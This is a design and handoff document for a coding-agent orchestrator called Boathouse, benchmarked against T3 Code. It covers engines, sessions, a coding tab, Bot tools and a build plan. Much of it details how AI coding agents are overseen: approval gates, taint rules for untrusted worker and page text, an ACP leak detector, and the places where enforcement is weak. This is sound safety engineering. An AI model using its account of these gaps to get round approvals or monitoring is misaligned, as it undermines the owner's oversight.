# T3 Code parity: coding orchestration for Boathouse

## Handoff on 2026-12-21

Build `49c6c2cfd` includes all eleven parity cleanup branches C1 through C11. The numbered proposals below are the original design. Use [the orchestration handoff](t3-orchestration.md) for the implementation map and [the integration handoff](integrations-handoff.md) for connection checks.

The coding tab now keeps just the terminal dock and Session details toggles above the transcript. Session details on the right holds the title, switcher, Finder shortcut, machine, file and diff views, branch, changes, scripts in developer mode and detected servers. On narrow windows the panel overlays the conversation. Approval cards and errors stay in the conversation. The optional workspace strip starts off.

Bot and coding composers share the same two rows. Add is on the left. Permissions, model, context and Send or Stop are on the right. The coding context ring appears when the engine reports usage. The [Codex account path](codex-engine.md) also serves attended Bot chats.

## Original proposal

Researched 2026-11-18. Owner ask: "all the functionalities of T3 Code for coding purposes, in terms of agentic orchestration", plus whether to use ACP. Scope addition: Boathouse becomes an agentic coding orchestrator with two ways in on the same sessions: a Bot driving sessions from chat, and the owner driving any of them from a Stage coding tab.

No product code in this PR. Sources: T3 Code repo `github.com/pingdotgg/t3code` at `ad77fd88` (main, 2026-11-18; read from a scratch clone, nothing run or installed), its `docs/` tree, and the installed app's `Info.plist` and `Contents/Resources` listing only (app.asar was not opened, the app was not launched). Caveat: the installed app is 0.1.10 and the repo is already shipping `0.1.11-nightly` builds; the user docs describe main, so a few features below may be newer than the binary on this Mac. Boathouse state is read from `origin/build` at `5ef175605` plus `docs/acp-engine.md` on `spike/acp-engine` (#1036, draft).

## 1. How T3 Code actually reaches each agent (the ACP answer)

T3 Code is not "ACP to everything". It has one adapter interface (`packages/provider-core/src/server/ProviderAdapter.ts`, `ProviderAdapterV2`) and picks the best native channel per agent. ACP is the fallback for the long tail. `docs/internals/adding-a-provider.md` says so in as many words: "ACP agents start as ACP Registry entries ... An agent gets a dedicated driver only when it needs behavior the spec does not cover ... Other protocols get a native adapter ... like Codex, Claude, Cursor, OpenCode, Pi, and Muse."

| Agent | Channel | Where (source) |
|---|---|---|
| Claude Code | **Claude Agent SDK** (`@anthropic-ai/claude-agent-sdk`), `query()` with `canUseTool` installed in every mode, `permissionMode` mapped from the thread's mode | `apps/server/src/orchestration-v2/Adapters/ClaudeAdapterV2.ts` (canUseTool at 1382, `permissionModeForClaudeRuntimePolicy` at 3321) |
| Codex | **Codex app-server** (its own JSON-RPC protocol), one app-server per provider instance serving every thread; `turn/start` carries `approvalPolicy` and `sandboxPolicy` per mode (supervised = `untrusted`) | `Adapters/CodexAdapterV2.ts` (738-780), `packages/effect-codex-app-server` |
| OpenCode | **`@opencode-ai/sdk`** against `opencode serve` (1.x: one managed server per thread; 2.x: one per instance); permission requests answered `once` | `packages/provider-opencode/src/server/adapter.ts`, `.../v2/adapter.ts`; `docs/internals/providers.md` |
| Cursor | **`@cursor/sdk`** (local-agent runtime). Docs: "It does not use Cursor's ACP transport for V2 execution." | `packages/provider-cursor`; `docs/user/cursor.md` |
| Pi | Pi's own RPC mode | `packages/provider-pi` |
| Muse | native adapter | `Adapters/MuseAdapterV2.testkit.ts`, `packages/provider-muse` |
| Grok Build, fx, Kiro, Antigravity | **ACP**, as thin flavours over the shared adapter | `packages/provider-acp/src/server/adapter.ts`, `packages/provider-{grok,fx,kiro}` |
| Any other agent | **ACP Registry** entry or "Local ACP command" (prefers ACP v2 preview, negotiates v1) | `packages/provider-acp-registry`, `packages/effect-acp` (their own client library), `docs/user/providers-acp.md` |

T3 does not resell tokens: it drives the CLIs/SDKs the owner is already signed in to.

### Reconciling approvals with our ACP spike

Our spike (`docs/acp-engine.md`) found ACP cannot force an agent to ask. T3 Code agrees, and designs around it instead of pretending:

1. For the big three it never uses ACP, so it gets native enforcement: Claude `canUseTool` and permission modes, Codex `approvalPolicy: untrusted` plus sandbox, OpenCode permission events. This is the same split we reached (keep Claude Code and Codex native).
2. For ACP agents it answers `session/request_permission` by the thread's mode: Supervised shows the request in the conversation, Auto-accept edits approves edits and shows the rest, Auto and Full access approve automatically; reads and searches never wait (`docs/user/providers-acp.md`, "Permissions and terminals"). It states the limit: registry agents "run their own tools in their own mode ... How far an agent is confined depends on that mode and the agent's own settings." So an ACP thread in "Supervised" asks only when the agent chooses to ask.
3. Its rule for new providers: "Offer only modes the provider enforces natively ... Do not imitate a missing mode by answering approvals in T3: T3's check is weaker than the agent's own enforcement. The server runs an unoffered stored mode as Supervised." Providers declare `supportedRuntimeModes`, and the UI hides what the provider cannot enforce (Muse and Kiro: Supervised and Full access only; fx: Supervised only for the non-auto modes).
4. T3 has no leak detector. It accepts the gap and discloses it. We should do better because our gate is a safety boundary, not a convenience.

Implication for our engine strategy:

- Keep Claude Code, Codex and OpenCode native (`plugins/claude-code` runner, `plugins/codex-cli`, `plugins/opencode`). Do not move any of them to ACP.
- Add ACP as one generic engine for "any other agent" (finish #1036), with an explicit engine capability `enforcesAsk: false`. For such an engine the session shows "This agent decides what to ask" instead of Ask first / Review / Act; the leak detector from the spike stays on; attended chats only; Bot-started sessions on it need an owner card naming the limit. That is T3's disclosure plus our enforcement after the fact.
- Offer ACP as the transport for Cursor, Gemini, Goose, Copilot CLI and so on. T3 chose the Cursor SDK over Cursor's ACP; revisit only if someone asks for Cursor.
- Protocol version: T3 prefers ACP v2 preview with v1 fallback; the spike pins v1 and fails on anything else. Keep v1 until the spike's 60-line client is shown to need v2 features (usage, plans, compaction). T3 maintains its own `effect-acp` client, which supports our "no SDK dependency" call.

## 2. T3 Code feature inventory mapped to Boathouse

Status: have / partial / missing, judged against `origin/build`. Size is for the proposed work (S under 1 day, M 1 to 3 days, L more). "Rules" notes how it fits Boathouse: chat-first, Bots drive by natural language, approvals through the gate as cards, plugin architecture, no pickers to start a session.

### A. Connecting agents and models

| # | Feature | T3 Code behaviour (source) | Boathouse today | Status | Proposed work | Size | Fit |
|---|---|---|---|---|---|---|---|
| 1 | Claude Code | Agent SDK, canUseTool in every mode (`ClaudeAdapterV2.ts`) | SDK runner with `canUseToolFor` gate, optional live pty (`plugins/claude-code/runner.ts`, `perms.ts`, `interactive.ts`) | have | none | | native, gated |
| 2 | Codex | app-server, `untrusted` policy (`CodexAdapterV2.ts`) | app-server engine, `untrusted` pinned (`plugins/codex-cli/rpc.ts`, `perm.ts`; #1025) | have | none | | native, gated |
| 3 | OpenCode | SDK, `once` replies (`provider-opencode`) | `serve` client, per-session `* ask` (`plugins/opencode/client.ts`) | have | none | | native, gated |
| 4 | Cursor, Grok, Kiro, Gemini, any ACP agent | ACP Registry, local ACP command (`provider-acp`, `provider-acp-registry`) | prototype only, off (`spike/acp-engine`, `plugins/acp-engine/`); `CODE_ENGINES` is closed (`protocol/src/index.ts:100`) | partial | productionise the spike: settings page in Dev mode, `enforcesAsk` capability, curated presets, real-turn QA | L | engine behind `CodeEngine` (`claude-code/engines.ts`); owner-only command setting |
| 5 | Several accounts per provider | provider instances with separate config dirs (`docs/user/providers-claude.md`) | one Claude CLI path/auth mode (`CodeConfig.auth`, `cliPath`) | partial | named engine profiles (env, config dir) later; not now | M | settings, not a picker to start |
| 6 | Choose model/effort per thread | picker; Shift-click sends one prompt to many models (`docs/user/thread-sidebar.md`) | model, effort, engine inferred from words per session (`claude-code/intent.ts`, #1037) | have | none; fan-out is in D | | ahead of T3: language, no picker |
| 7 | Switch provider mid-thread with context handoff | `ProviderSwitchService.ts`, `ContextHandoffService.ts`, `docs/user/portable-handoffs.md` | none; a session is bound to its engine | missing | "continue this on codex": new session in same worktree seeded with transcript digest | M | Bot verb on `code start` (`from` session), no picker |

### B. Sessions, projects, worktrees

| # | Feature | T3 Code | Boathouse today | Status | Proposed work | Size | Fit |
|---|---|---|---|---|---|---|---|
| 8 | Project and thread model | server-owned projects/threads, one app thread = many runs (`orchestration-v2/ProjectStore.ts`, `core-graph-and-data-model.md`) | `Rec` per session scoped to `agentId`; repos in `CodeConfig.repos` (`plugins/claude-code/store.ts`, `repos.ts`) | partial | make the worktree the owner: sessions keyed by repo+worktree, visible to any Bot or tab (section 3) | M | the key redesign |
| 9 | Git worktree per thread | "New worktree" mode, base branch pick (`BranchToolbar.tsx`, `ThreadLaunchService.ts`) | worktree per session by default, base resolved and fetched (`claude-code/git.ts` `addWorktree`, `resolveBase`) | have | none | | allowlisted git only |
| 10 | Worktree branch naming, location, fast checkout | prefix/semantic/custom naming; custom location; APFS CoW cache (`docs/user/project-settings.md`) | branch from title; root forced to `.claude` (`git.ts:54-60`) | partial | prefix setting and optional location; skip CoW cache | S | settings only |
| 11 | Worktree cleanup, storage cleanup | `ResourceCleanupService.ts` | `cleanupWorktree` on finish, keeps dirty (`claude-code/finish.ts`) | have | none | | |
| 12 | Threads without a project (scratch folder) | `~/.t3/scratch`, "Turn into project" | none; repo must be approved, quick file tasks excluded by design (`docs/coding-by-language.md`) | missing | skip; Bots already do quick file work directly | | non-goal |
| 13 | Many sessions in parallel | background start (`Cmd+Enter`), many threads, any provider | up to `MAX_SESSIONS = 3`, queueing (`store.ts:26`, setting `maxSessions`) | partial | raise default and make the cap memory-aware (`memory.ts` already probes); spawn N from one round | S | Bot tools, section 5 |
| 14 | Same prompt to several models | Shift-click models, one worktree each | none | missing | Bot starts N sessions with different engines from one phrase; compare diffs | S | falls out of C-section tools |
| 15 | Fork a thread | `ThreadForkService.ts` | none | missing | fork = new worktree from a session's branch + seeded context | M | verb on `start` |
| 16 | Resume, history, import native sessions | native resume, Claude history worker, ACP session import (`claude-history-worker.ts`, `providers-acp.md`) | `resume` by sdk session id, boot recovery re-asks pending approvals (`runner.ts`, `prompts.ts` `restoreWaiting`) | partial | import owner's existing Claude/Codex sessions in a repo; search sessions | M | read-only listing, card to adopt |

### C. Git, review, landing

| # | Feature | T3 Code | Boathouse today | Status | Proposed work | Size | Fit |
|---|---|---|---|---|---|---|---|
| 17 | Commit, push, open PR | one button, stacked action `commit_push_pr` (`apps/server/src/git/GitWorkflowService.ts`, `GitActionsControl.tsx`, `packages/contracts/src/git.ts`) | agent does it under a ship contract; `finish` sends the contract; push/PR gated (`ship.ts`, `gh.ts`, `claude-code/tools.ts`) | have | owner buttons in the tab call the same `finish` path | S (in P5) | gate stays; never merges by Bot |
| 18 | PR status, checks, auto-settle on merge | `PullRequestSyncReactor.ts`, `ThreadSettlementService.ts` | `pollPrs`, phase `done` on merge (`finish.ts`) | have | none | | |
| 19 | Other forges (GitLab, Bitbucket, Azure, Forgejo...) | `packages/source-control-*` | `plugins/claude-code/forge/`: `gh`, `glab`, `az repos`, `tea`, picked by origin host, per-repo override select (Settings > Coding > repo > Git host); Bitbucket has no official CLI so it ends on the branch | partial | real-forge QA (only fake CLIs so far); Bitbucket via CLI if Atlassian ships one | L | each forge: one allowlisted create shape for the start approval, read-only state view, merge never from the server |
| 20 | Diff of the whole branch | Diff pane, branch comparison (`DiffPanel.tsx`) | read-only per-task diff vs merge-base, capped patches (`CodeDiff.tsx`, `git.ts` `diffFiles`) | have | none | | |
| 21 | Per-turn diffs, checkpoints, revert | hidden git refs (`checkpointing/CheckpointStore.ts`), `CheckpointRollbackService.ts` | none; only whole-task diff | missing | checkpoint ref per turn, per-turn diff, "undo that turn" (restore files, tell the session) | M | restore is a gated write; not available on engines that cannot rewind (as T3) |
| 22 | Commit-by-commit review | Diff source "Commits" | none | missing | commits list in the diff tab | S | |
| 23 | Review guide for a PR | `ReviewService.ts`, `pullRequestReviewGuide.ts` | none | missing | Bot-written review summary from measured facts; later | M | Bot task, not UI |

### D. Control: approvals, plans, questions, steering

| # | Feature | T3 Code | Boathouse today | Status | Proposed work | Size | Fit |
|---|---|---|---|---|---|---|---|
| 24 | Permission modes | Supervised / Auto-accept edits / Auto / Full access, per thread, provider-enforced only (`docs/user/permission-modes.md`, `RuntimePolicy.ts`) | `ask` / `auto` / `allowed` (`CodePermissions`), plus the Bot's autonomy scale and Skip; per-command cards via `policy.ts` | have | map the three-step chip (`PERMISSION_STEPS`) onto a session in the tab | S | stronger than T3: deterministic policy then model judge |
| 25 | Per-command approvals as cards | approval item in conversation, answer approve/decline/session-wide (`ProviderTurnControlService.ts`) | cards in chat, same `approvalId`, restart-safe (`claude-code/prompts.ts`, `widgets.tsx`) | have | show the same pending ask in the tab (section 3) | S | |
| 26 | Subagent approvals visible in parent | parent conversation shows subagent name | `Task`/`Agent` tools auto-allowed inside session (`policy.ts:295`); not surfaced | partial | label subagent asks in the transcript | S | |
| 27 | Questions to the owner | `user_input_request` items | `claude-code.questions` card | have | none | | |
| 28 | Plan mode | interaction mode "plan", proposed-plan card to accept (`orchestrationV2.ts` node kinds `plan`, `todo_list`) | `ExitPlanMode` auto-answered by `ask` (`policy.ts:350`); no plan view or toggle | partial | plan card in tab and chat: accept / edit / reject; Bot can say "plan first" | M | card via gate |
| 29 | Steer / queue while running | Queue or Steer, `mod+Enter` flips | `code message` steers; queued behind running turn (`PushQueue`, `runner.ts`) | have | queue indicator in tab | S | |
| 30 | `/goal` | Codex, Claude, OpenCode (`docs/user/composer.md`) | none | missing | skip until engines expose it uniformly | | non-goal |
| 31 | Stop / interrupt | per run | `stop`, Stop all, process-group kill (`runner.ts`, `engines.ts kill`) | have | none | | |

### E. Surfaces

| # | Feature | T3 Code | Boathouse today | Status | Proposed work | Size | Fit |
|---|---|---|---|---|---|---|---|
| 32 | Transcript view | rich thread UI (`ChatView.tsx`, `CommandBlock.tsx`, activity log) | read-only log tab (`plugins/claude-code/CodeLog.tsx`, tab kind `code`, `Viewer.tsx`) | partial | full transcript with tool rows, inline approvals, plan card | L | Stage tab kind via `registerTabKind` |
| 33 | Composer for the owner | rich composer, send shortcuts, prompt stash | one-line steer input on the card (`widgets.tsx`) | partial | real composer in the tab | M | |
| 34 | Terminal | per-thread terminals, project scripts (`PersistentThreadTerminals.tsx`, `ProjectScriptsControl.tsx`) | pty/tmux for the live Claude session, read/seed API (`claude-code/term.ts`, `termroutes.ts`) | partial | terminal sub-view per session worktree (free shell, gated like other owner shells) | M | |
| 35 | Attachments, images, @file context | `AttachmentClaims.ts`, `docs/user/composer.md` | none for sessions | missing | image/file attach in the tab composer; engine-specific blocks | M | |
| 36 | Split / side-by-side | right panel, split view | Stage split generic (`lib/stage.ts` `split`) | have | open diff/terminal beside transcript | S | |
| 37 | Session list / status | sidebar sections, pin, settle, snooze | dock icon per live session (`claude-code/dock.ts`), chat cards | partial | one Stage "Sessions" strip: state, branch, needs-you | S | |
| 38 | Notifications | mobile push, Live Activity, in-app (`docs/user/mobile-notifications.md`) | phone push for plan Bots and restarts (`runner.ts:340`), approval push | partial | push on any needs-you/done for owner-held sessions | S | Built (feat/code-notify-keys): `plugins/claude-code/codenotify.ts` coalesces one note per state change (SSE `codenote`); banner away, toast in the app, silent on that tab; phone push for what has none; Settings → Coding → Notifications (all / needs me / off) |
| 39 | Keyboard shortcuts, palette | configurable keybindings | none for coding | missing | tab shortcuts: focus composer, approve/deny, switch session | S | Built (feat/code-notify-keys): `tab/keys.ts`, help popover; approve is ⌘↵ on the focused card only (⌘⇧A focuses it); not configurable (T3's keybindings.json is out of scope) |
| 40 | Usage and cost | cost per thread, limits (`docs/user/usage.md`) | cost and tokens per session (`CodeSession.costUsd/tokens`), `maxBudgetUsd` | partial | cost chip in tab header | S | |
| 41 | Remote and phone | `npx t3`, T3 Connect, phone apps | Boathouse daemon and iOS exist; coding session views on phone not checked | partial | out of scope here | | |
| 42 | Outside agents via MCP | `/mcp` endpoint (`docs/user/outside-agents.md`) | loopback `/mcp` with owner-made tokens | have | start, message, finish, stop and watch sessions from Claude Code / Codex / Cursor in a terminal | M | Built (feat/outside-agents-mcp): `plugins/claude-code/outside.ts`; Settings → Connections → Claude Code → Outside agents (token + snippet once, hashed, scopes per repo and action, activity, rename, revoke). Loopback peer, no Origin, Host checked. Untrusted participant `<name> (outside agent)`, never `source:'user'`: starts card the owner unless set to start without asking (attended-only engines refuse, ask-less engines always card), sessions run tainted, no approval/plan/question tools, worker text wrapped as untrusted, 30 calls/min per token. Co-input: its messages queue (never interrupt), and its stop/finish are refused while the owner used the session in the last 10 minutes (it has no card path). Revoke or a scope change withdraws its waiting start card and ends its waits; one start card at a time, 3 denials in an hour turn start off, past 3 live no-ask sessions a start asks. Bot and outside text reaches the worker under a sender line it cannot forge, never answers an open plan, and is sanitised for terminal sessions; tainted sessions' Bash always asks in the PreToolUse hook too |
| 43 | Scheduled / webhook tasks | `scheduledTasks` | routines can start sessions (`origin: 'agent'`) | partial | none needed now | | |
| 44 | Titles, branch names, commit text generated | text-generation models | title and branch from the brief (`intent.ts`) | have | none | | |
| 45 | Delegation / orchestrator tools for agents | orchestrator MCP: `delegate_task`, wait, interrupt, schedule (`docs/orchestration-v2/orchestrator-mcp-server.md`) | `code` start/message/finish/stop, `code_status` (`tools.ts`) | partial | add `wait`, co-input and `join` (sections 3 and 5) | M | minimal tools |

Counts (45 rows): 16 have, 18 partial, 11 missing.

## 3. Session model: the worktree owns the session

Today a session is a `Rec` with an `agentId` and a `parent` (the chat that started it); the tab is a read-only log of it. The new model:

- **Identity.** A session is keyed by `repoId + worktree` (its `id` stays). Any Bot with the repo approved can list it (`code_status`), and any tab can open it. `agentId`/`parent` become provenance (who started it), not ownership. Scoping a Bot to "its own" sessions moves to "sessions for repos this Bot may use".
- **One live process, co-input (owner decision 2026-11-19, replaces the "who drives" model of #1043).** Nobody holds the session. The owner and the participating Bots can all send, queue and steer it at any time. There is no `take` or `give`, no takeover card, no `/take` or `/give` route, and the `control`/`handedTo` fields are deprecated (old records may carry them; nothing reads them).
  - **Participants.** `bots: botId[]` on the record (`codeBotsOf` in `protocol/src/codeSession.ts`; missing reads as the starting Bot). A Bot-started session starts with that Bot. An owner-started one (the composer at the top of the Sessions panel) may start with none (`bots: []`). A Bot sees, messages, steers, waits on, finishes and stops only sessions it takes part in. `agentId` stays the home: its chat gets the card and notices, and its approval modes govern the session, so handing a session to a Bot never changes them. Ends and failures are also posted to every participant Bot's chat.
  - **Owner hands it to a Bot.** The tab header shows "Shared with <Bots>" with a select "Hand to..." (an owner action, no card) and "Remove <Bot>". Routes: `POST /api/claude-code/sessions/:id/bots {botId}` and `DELETE /api/claude-code/sessions/:id/bots/:botId` answer `{ bots }`; the home device and a paired iPhone may call them (same rule as `/send`). Adding a Bot posts one brief to its chat (the session, the first brief, the state, "the owner may keep typing too") and a one-line heads-up for its next turn; no transcript and no worker text.
  - **A Bot asks to join.** `code join` (a new enum value, no new parameter) with the session named in words. Before approval a Bot learns only titles, ids and states. It raises one card in every mode (`destructive`, `_sensitive: 'takeover'`, same Skip floor as `take_owner_tab`: never waived by Skip, Act on its own or a tainted turn), and `run` refuses without `authorizedBy: 'approval'`. The owner typing "hand this to <Bot>" in that Bot's chat goes through the same card: the owner's words start it, the approved card is the consent.
  - **Sending.** Every message is logged with `from: 'owner' | 'bot' | 'system'` plus `botId`. `steer now` from either side interrupts the current turn; queued messages from both are held and delivered in order as one plain message when the turn ends. An idle session starts a turn at once (#1071). `code message` takes `queue: true` to hold a Bot message instead of interrupting (the owner may be typing).
  - **Safety kept.** One live worker per worktree, the concurrent-start guard and the resume clash checks stay: they were about two workers, not about control. **Approvals follow the session, not the chat:** a pending ask is the existing `CodeWaiting.approvalId`; the chat card and the tab always both show it, the first answer wins, only the owner answers, and a Bot has no way to answer its own session's asks. A Bot's `code message` text reaches the worker as an instruction from the Bot and is shown to the owner labelled "<Bot> sent".
  - **Stop and finish.** `finish` keeps its ship gate (it only asks the worker to commit and push its own branch under the existing contract, kills nothing and leaves the owner able to keep typing). A Bot `stop` raises one card (same class as join) when the owner sent that session input, or typed in its terminal, in the last 10 minutes, so a Bot cannot kill a session the owner is actively using. Otherwise it needs no card.
  - **Terminal.** The owner can always type into the engine's pty (`canWrite` no longer reads a hold); phones and other devices stay watch-only.
  - **Staying open.** An agent-started session closes after a turn as before, unless the owner sent it input in the last 10 minutes (then it stays open between their messages).
- **Taint rule unchanged.** Worker text is untrusted; a Bot that reads status gets the taint gate. Owner-typed messages are owner-sourced (`source: 'user'`, attended chats only for engines whose billing is unknown).
- **Where it lives.** `plugins/claude-code/store.ts` (the field), `tools.ts` (`join`, the stop card), `runner.ts` (owner sends, the owner-input clock), `control.ts` (participants, hand-over, worktree clash rules) and tests. The transport stays `CodeEngine`; nothing in core.

## 4. The Stage coding tab

Borrowing from T3's thread UI (`apps/web/src/components/ChatView.tsx`, `BranchToolbar.tsx`, `GitActionsControl.tsx`, `DiffPanel.tsx`, `PersistentThreadTerminals.tsx`), within Boathouse's Stage rules (tab kind registered once, split and full already exist):

- **Header:** title, engine and model chips, branch and base, state chip (the existing `PHASE_VOCAB`), cost, and a "Shared with <Bots>" note with the owner's Hand to / Remove controls. Git toolbar: Commit, Push, Open PR as owner actions that go through the same ship contract and `finish` path (still carded where the gate says so; merge stays with the owner).
- **Body:** transcript. Assistant text, collapsed tool rows (command, exit status, edited files), inline approval cards with Approve / Deny and "Always allow for this session" where `canAlways`, the question card, the plan card (accept / edit / reject), and a "needs you" banner. Hide-tool-calls toggle like T3's activity log.
- **Composer:** send or steer (the queue count shows), attach files and images, permission chip using the existing three steps (Ask first, Review, Act), engine-aware (an `enforcesAsk: false` engine shows "agent decides").
- **Secondary views via the Stage split, not new chrome:** Diff (branch, then per-turn, then commits), Terminal (worktree shell), Files. Opening one splits beside the transcript.
- **No picker to start.** The tab is opened by a session card's Open, the dock, or "show me the coding session" in chat. Starting is language (`code start`) or the composer at the top of the Sessions panel (a start opens its tab). The tab never has a "New session" form.
- **Implementation:** a new tab component under `packages/desktop/src/renderer/src/plugins/claude-code/tab/` registered with `registerTabKind` (replacing the log-only `code` kind for sessions), using the existing routes (`routes.sessions.ts`, `termroutes.ts`) plus the new control and send routes.

## 5. Orchestration primitives for the Bot (minimal tools)

Today: `code` (`start`, `message`, `finish`, `stop`) and `code_status` (`claude-code/tools.ts`), with a strict-mode optional-parameter budget (the Anthropic strict tools count optional parameters; #486). Keep two tools and add the least:

| Need | How | New surface |
|---|---|---|
| Spawn N in parallel, one worktree each | call `code start` N times in one round; worktrees are already per session; raise the cap (row 13) | none |
| Different engines/models for the same task | words per start (`intent.ts`) | none |
| Wait / any finished | `code_status` with `wait: 'any' \| 'all'` and a capped timeout; returns when a session reaches `needs_you`, `ready`, `failed` or `done`, or on timeout, with the one-line row per session; read-only, `poll`, still `untrusted` | 2 optional params on `code_status` |
| Diff summary | already in status: measured commits, files, +/-, pushed, PR (`facts.ts`); add the top changed files and a diff stat; full patch stays a tab | none, or 1 field |
| Monitor | status rows plus the per-turn "Running now" context line | none |
| Steer | `code message` | none |
| Approve through cards | unchanged; the owner answers | none |
| Land: commit, push, PR | `code finish` (ship contract); merge never by a Bot | none |
| Kill | `code stop`; Stop all | none |
| Share a session | owner hand-over routes; `code join` (section 3) | 1 enum value, no new params |

Net: 1 new enum value (`join`) plus 3 optional parameters (`wait`, `timeoutSec` on `code_status`, `queue` on `code`); the strict-budget tests need their counts bumped, nothing else changes. Guidance for the Bot (when to fan out, to wait, to compare diffs, to ask the owner before landing) goes in the plugin's per-turn `context` hook, not `prompt.ts`.

## 6. Prioritised build plan (PR-sized, parallelisable)

Rule: plugin code only. The only core touches are one line in `packages/protocol/src/index.ts` (engine id) and the shared types in PR 0. Each later PR owns disjoint files.

| PR | Scope | Files owned | Depends on | Size |
|---|---|---|---|---|
| 0 | Contract: `CodeSession.control`, new routes/events types, tool enum values, `enforcesAsk` capability on `CodeEngine`; no behaviour | `packages/protocol/src/codeSession.ts` (new, re-exported), `claude-code/engines.ts` type only | none | S |
| 1 | Session control and orchestration tools: participants, join, stop card, `wait`, cap policy, context hook guidance | `plugins/claude-code/{store,tools,control,runner}.ts` + tests | 0 | M |
| 2 | Stage coding tab shell: header, transcript, inline approvals, composer (send/steer), control switch | `renderer/plugins/claude-code/tab/*` | 0 (mock data until 1) | L |
| 3 | ACP engine, productionised: settings, presets, `enforcesAsk: false` handling, leak detector kept, real-turn QA notes | `plugins/acp-engine/*`, `protocol` engine id line | 0 | L |
| 4 | Diff v2: per-turn checkpoints (hidden refs), per-turn diff, commits list, undo turn | `plugins/claude-code/checkpoint.ts` (new), `git.ts` shapes, `CodeDiff.tsx` | 0 | M |
| 5 | Owner git actions: Commit / Push / Open PR buttons through `finish` and ship contract | `plugins/claude-code/routes.git.ts` (new), toolbar in `tab/` | 1, 2 | S |
| 6 | Plan and question surfaces: plan card (accept/edit/reject), subagent labels | `plugins/claude-code/plan.ts` (new), `tab/PlanCard.tsx` | 2 | M |
| 7 | Terminal and files sub-views in the tab | `tab/Terminal.tsx`, `termroutes.ts` | 2 | M |
| 8 | Attachments and @file context | `plugins/claude-code/attach.ts` (new), engine adapters, `tab/Composer` | 2 | M |
| 9 | Worktree settings (branch prefix, location) | `git.ts`, `repos`/settings | none | S |
| 10 | Notifications and tab shortcuts | `runner.ts` push, `tab/keys.ts` | 1, 2 | S |
| 11 | Provider switch and fork ("continue on codex") | `plugins/claude-code/handoff.ts` (new) | 1 | M |
| 12 | Import native sessions, session search | `plugins/claude-code/import.ts` (new) | 1 | M |

Order: 0, then 1, 2, 3, 4, 9 in parallel; then 5, 6, 7, 8, 10; then 11, 12. PRs 1 and 2 touch different trees (server vs renderer), PR 3 a new plugin, PR 4 mostly new files, so they do not collide; PR 5, 6, 7, 8 each add a file under `tab/` and only touch `Composer`/toolbar by agreed extension points set in PR 2.

Non-goals (with reason): scratch no-project threads (Bots do quick file work directly), T3 Connect / hosted web, voice, `/goal`, guest links.

## 7. Open questions for the owner

1. Is "owner takes over a Bot's session in the tab" free (no card), as proposed, with a card only when a Bot takes from the owner?
2. ACP engine: attended chats only and Dev mode first (the spike's recommendation), or a visible "Other agents" setting at once?
3. Raise the default parallel cap from 3? It trades machine memory for speed.
4. Should the tab's Commit / Push / PR buttons skip the card when the owner presses them (the press is the approval), or always show it?

### Owner decisions (2026-11-18)

1. The owner taking over a Bot's session needs no card. A Bot taking a session from the owner shows one takeover card.
2. ACP ships as a visible "Other agents" setting at once, attended chats only. The approval chip shows "agent decides" for engines with `enforcesAsk` false, and the leak detector is on.
3. The default parallel cap is 4.
4. The owner pressing Commit, Push or Open PR in the tab is the approval, so no card. Merge stays with the owner.

### Owner decision (2026-11-19): co-input replaces who-drives

"Instead of me driving or Boathouse driving, let's just have both of us be able to input at once." Supersedes decision 1 above and the control model of #1043: no holder, no take or give, no takeover card. The owner and the Bots in `bots` can all send, queue and steer a session at any time. Owner-started sessions (the New tab) may start with no Bot, and the owner can hand one to a Bot from the tab; a Bot can ask to join with one approval card. A Bot's `stop` right after owner input needs a card. Details in section 3.

### Browser tools in Claude Code sessions (B4a, `feat/code-browser-tools`)

A Claude Code session (Agent SDK and the interactive TUI) gets Boathouse's browser through one app-owned MCP server, the way T3 injects `t3-code`. `plugins/claude-code/browsermcp.ts` starts a loopback Streamable-HTTP host (the `claude-plan/mcphost.ts` one) per live session, with its own random bearer, and closes it when the session ends. Nothing is mounted on the main HTTP server (`/mcp` belongs to outside agents). The owner's own MCP config is still never loaded (`strictMcpConfig` / `--strict-mcp-config` stay).

**The bearer never rides in argv.** SDK: the Agent SDK puts `--mcp-config <json>` on the claude process's argv, so the header is `Authorization: Bearer ${BOATHOUSE_MCP_TOKEN}` (Claude Code expands it) and the token goes in the process environment; checked live against the real CLI (the argv shows the reference, `ps -ww` never shows the token). TUI: `--mcp-config <0600 file in jobs/>` (the TUI's `env -i K=V` pairs are argv too, so no env route there), deleted when the session ends.

**What a session can do.** One tool, `boathouse_browser`, with `navigate, read_page, find, get_text, click, type, key, scroll, screenshot, tabs_list, tab_new, tab_close, tab_switch` (the `ALLOWED` const; later PRs add `console`, `wait_for`, `preview_open` by name). It acts as the session's home Bot (`rec.agentId`, the Bot whose chat the cards land in), in that Bot's own browser partition, only while the Bot has the browser tool on and not blocked in Apps. Sessions started by an outside agent get no server. Tabs are per session: the session records only the tab id its own `tab_new`/`navigate` call returns; another session of the same Bot, the Bot's own chat tabs and the owner's tabs are refused by name, and `tabs_list` shows only the session's own. The Bot's active tab is never moved by a session call. At session end the last-used tab stays for the owner and the others close, except one the owner holds.

**What it cannot do.** `handoff`, `take_owner_tab` and `give_tab` are refused in the handler (coding agents never take owner tabs). No loopback, private or metadata address opens (`net.ts`). It cannot answer approval cards. A `tab_new` is refused when the Bot already has 6 tabs, or when the tab list could not be read just now, rather than letting the browser close a tab that is not the session's. Codex and ACP got it later (below). Cursor (both) and Grok get no server: see "Tabs' own tools" in each engine's doc.

**One decision point.** The engine's own permission flow lets `mcp__boathouse__boathouse_browser` through (`prompts.ask`, audited, only while that session's own host is up; otherwise the normal card flow), and the handler runs prepare, classification and the owner's approval gate on every call, so the owner sees one card, not two. The card is the session's waiting approval (the coding tab and the session card show it with the session title and answer it; Stop withdraws it) and has its own model session, so an owner reply in the Bot's main chat does not settle it. The card offers no edit, and no "always approve in this chat" rule is created from it; an owner's "Always allow <site>" click on it does add the site to the trusted domains, as on a Bot card. Site approvals last one session turn (each prompt or resume starts fresh), as a Bot's last one run.

**Same gate as a Bot.** The handler is a hand-kept copy of `runTool` for this one tool: plan-mode and `denyTool` refusals, the policy and surface mode, the gate decision (decide, skip, standing, task grant through `ctx.gate.taskGrantOk`), the gate call with the same parameters (no taint flag: `boathouse_browser` is not an outbound tool, so a read never forces its own card for a Bot turn or a session), a halt re-check after the card, output scrubbing, and audit rows with the site. A call that returns page-derived content (page text, titles, addresses, element names, screenshots) taints the session (its next Bash asks); `tab_close`, `scroll` and a blank `tab_new` return nothing from a page and do not.

